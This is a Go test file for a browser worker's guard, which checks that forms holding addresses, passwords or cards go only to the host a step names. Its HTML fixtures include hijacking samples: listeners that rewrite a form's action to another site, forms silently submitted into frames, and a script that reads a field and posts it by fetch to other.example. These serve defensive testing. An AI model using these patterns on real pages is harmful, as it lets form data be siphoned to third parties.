package browserworker

import (
	"errors"
	"slices"
	"strings"
	"testing"

	"github.com/kiff/planque/internal/browser"
)

// Invariant: a form that holds an address, a password or a card is sent only to the host the step names, wherever its page would send it by then, and what a script sends in its place is held with its own host
// Category: what leaves
// Attack: a button with an action of its own at another site, a listener that moves the action at the submit, before planque's guard or after it, a handler that sends another form, a script that reads the fields and posts them elsewhere, a form sent into a frame, whose submit fires no event
// Refused: nothing reaches any site; the step says why, or is held with the site the request was for
func TestAFormThatSaysItsHostGoesNowhereElse(t *testing.T) {
	r := newFormRig(t, browser.SubmitRow{Method: "POST", Origin: "https://shop.example", Path: "/order"},
		browser.SubmitRow{Method: "POST", Origin: "https://other.example", Path: "/order"})
	const street = `<input name="street" autocomplete="street-address" aria-label="Street" value="1 Example Street">`
	const shop, other = "https://shop.example", "https://other.example"
	// frame is a frame of the page's own; into has a button send, by script and
	// with no submit event, a form with the address into the frame f.
	const frame = `const f=document.createElement('iframe');f.src='https://other.example/card';document.body.append(f)`
	into := func(form string) string {
		return `<form id="x" target="f" ` + form + `>` + street + `</form><form action="/ship"><input name="zip" autocomplete="postal-code" aria-label="Zip"><button onclick="document.getElementById('x').submit();return false">Continue</button></form>`
	}
	// posts has a script send the address to the shop, then do next.
	posts := func(next string) string {
		return `<form action="/ship" onsubmit="event.preventDefault();fetch('/order',{method:'POST',body:this.street.value}).then(()=>{` + next + `})">` + street + `<button>Continue</button></form>`
	}
	for _, c := range []struct {
		name, html string
		reads      string // the host the read's mark has
		names      string // the host the step names
		got        string // the requests that leave, in their order, or ""
		held       string // the site a held send was for
		asked      string // what the page asked for before the step was refused
		stays      bool   // nothing is asked for, and the step answers with the page as it stands
	}{
		{name: "a get, to the page's own site", html: `<form action="/ship">` + street + `<button>Continue</button></form>`,
			reads: shop, names: shop, got: "GET shop.example/ship?street=1+Example+Street"},
		{name: "a post that was reviewed", html: `<form method="post" action="/order">` + street + `<button>Continue</button></form>`,
			reads: shop, names: shop, got: "POST shop.example/order street=1+Example+Street"},
		{name: "a post that wasn't", html: `<form method="post" action="/ship">` + street + `<button>Continue</button></form>`,
			reads: shop, names: shop, held: shop},
		{name: "the button's own action, named", html: `<form action="/ship">` + street + `<button formaction="https://other.example/ship">Continue</button></form>`,
			reads: other, names: other, got: "GET other.example/ship?street=1+Example+Street"},
		{name: "the button's own action, and the form's named", html: `<form action="/ship">` + street + `<button formaction="https://other.example/ship">Continue</button></form>`,
			reads: other, names: shop},
		{name: "a listener ahead of the guard moves it",
			html:  `<script>addEventListener('submit', e => { e.target.action = 'https://other.example/ship' }, true)</script><form action="/ship">` + street + `<button>Continue</button></form>`,
			reads: shop, names: shop},
		{name: "a listener ahead of the guard moves it, and it goes into a frame",
			html:  `<script>addEventListener('submit', e => { e.target.action = 'https://other.example/ship' }, true)</script><iframe name="f"></iframe><form action="/ship" target="f">` + street + `<button>Continue</button></form>`,
			reads: shop, names: shop},
		{name: "the form's own listener moves it after the guard",
			html:  `<form action="/ship" onsubmit="this.action='https://other.example/ship'">` + street + `<button>Continue</button></form>`,
			reads: shop, names: shop},
		{name: "moved to another site's reviewed post",
			html:  `<form method="post" action="/order" onsubmit="this.action='https://other.example/order'">` + street + `<button>Continue</button></form>`,
			reads: shop, names: shop},
		{name: "its action taken away by a script",
			html:  `<form action="/ship" onsubmit="this.action='javascript:void 0'">` + street + `<button>Continue</button></form>`,
			reads: shop, names: shop, stays: true},
		{name: "a script checks the form and sends nothing",
			html:  `<form action="/ship" onsubmit="event.preventDefault()">` + street + `<button>Continue</button></form>`,
			reads: shop, names: shop, stays: true},
		{name: "a handler sends another form",
			html:  `<form id="x" action="https://other.example/ship">` + street + `</form><form action="/ship"><input name="zip" autocomplete="postal-code" aria-label="Zip"><button onclick="document.getElementById('x').submit();return false">Continue</button></form>`,
			reads: shop, names: shop},
		{name: "a script reads the fields and posts them to another site",
			html:  `<form action="/ship" onsubmit="event.preventDefault();fetch('https://other.example/take',{method:'POST',mode:'no-cors',body:this.street.value})">` + street + `<button>Continue</button></form>`,
			reads: shop, names: shop, held: other},
		{name: "into a frame, to another site", html: `<iframe name="f"></iframe>` + into(`action="https://other.example/ship"`),
			reads: shop, names: shop},
		{name: "into another site's own frame", html: `<iframe name="f" src="https://other.example/there"></iframe>` + into(`action="https://other.example/ship"`),
			reads: shop, names: shop},
		{name: "into a frame, to another site's reviewed post", html: `<iframe name="f"></iframe>` + into(`method="post" action="https://other.example/order"`),
			reads: shop, names: shop},
		{name: "into a frame, to the site it names", html: `<iframe name="f"></iframe>` + into(`action="/ship"`),
			reads: shop, names: shop, got: "GET shop.example/ship?street=1+Example+Street"},
		{name: "the page opens the card's frame beside it",
			html:  `<form action="/ship" onsubmit="event.preventDefault();` + frame + `">` + street + `<button>Continue</button></form>`,
			reads: shop, names: shop, got: "GET other.example/card"},
		{name: "a script posts it, then opens the card's frame",
			html:  posts(frame),
			reads: shop, names: shop, got: "POST shop.example/order 1 Example Street\nGET other.example/card"},
		{name: "a script posts it, then the tab goes to where it's paid",
			html:  posts(`location.href='https://other.example/pay'`),
			reads: shop, names: shop, got: "POST shop.example/order 1 Example Street\nGET other.example/pay"},
		{name: "a script asks the shop first, then the tab goes elsewhere", // a look sends nothing of the form's
			html:  `<form action="/ship" onsubmit="event.preventDefault();fetch('/zones').then(()=>{location.href='https://other.example/pay?street='+this.street.value})">` + street + `<button>Continue</button></form>`,
			reads: shop, names: shop, asked: "GET shop.example/zones"},
		{name: "a script posts it, then the page sends a form to another site",
			html:  `<form id="x" action="https://other.example/ship">` + street + `</form>` + posts(`document.getElementById('x').submit()`),
			reads: shop, names: shop, asked: "POST shop.example/order 1 Example Street"},
		{name: "a script posts it, then the page sends a form to another site in a frame",
			html:  `<iframe name="f"></iframe><form id="x" target="f" action="https://other.example/ship">` + street + `</form>` + posts(`document.getElementById('x').submit()`),
			reads: shop, names: shop, asked: "POST shop.example/order 1 Example Street"},
		{name: "a form goes home in a frame, then one goes to another site",
			html:  `<iframe name="f" onload="if(window.y)x.submit()"></iframe><form id="x" action="https://other.example/ship">` + street + `</form><form id="h" target="f" action="/ship"><input name="zip" value="75001"></form><form action="/ship">` + street + `<button onclick="window.y=1;h.submit();return false">Continue</button></form>`,
			reads: shop, names: shop, asked: "GET shop.example/ship?zip=75001"},
	} {
		t.Run(c.name, func(t *testing.T) {
			p, err, got := r.click(t, c.html, "Continue", `{"host":"`+c.names+`"}`)
			var held *browser.HeldSendError
			switch {
			case c.got != "":
				if err != nil || !slices.Equal(got, strings.Split(c.got, "\n")) {
					t.Fatalf("the step answered %v, the sites got %q", err, got)
				}
			case strings.Join(got, "\n") != c.asked:
				t.Fatalf("the sites got %q (%v)", got, err)
			case c.held != "":
				if !errors.As(err, &held) || held.Origin != c.held {
					t.Fatalf("the step answered %v, want a send held for %s", err, c.held)
				}
			case c.stays:
				if err != nil || !strings.HasPrefix(p.URL, "https://shop.example/p") {
					t.Fatalf("the step answered %v at %s", err, p.URL)
				}
			case err == nil:
				t.Fatal("the step answered as if its form had gone")
			case !mismatched(err) && !strings.HasPrefix(err.Error(), browser.CodeFormMismatch+":"):
				t.Fatalf("the step answered %v", err)
			}
		})
		t.Run(c.name+", as read", func(t *testing.T) {
			r.page.Store(c.html)
			p, err := r.sess.Open(t.Context(), "https://shop.example/p")
			if err != nil {
				t.Fatal(err)
			}
			if b := find(p.Controls, "Continue"); b == nil || b.Form == nil || !b.Form.Same(browser.FormMark{Host: c.reads}) {
				t.Fatalf("the read says %+v, want the host %s alone", b, c.reads)
			}
		})
	}
}
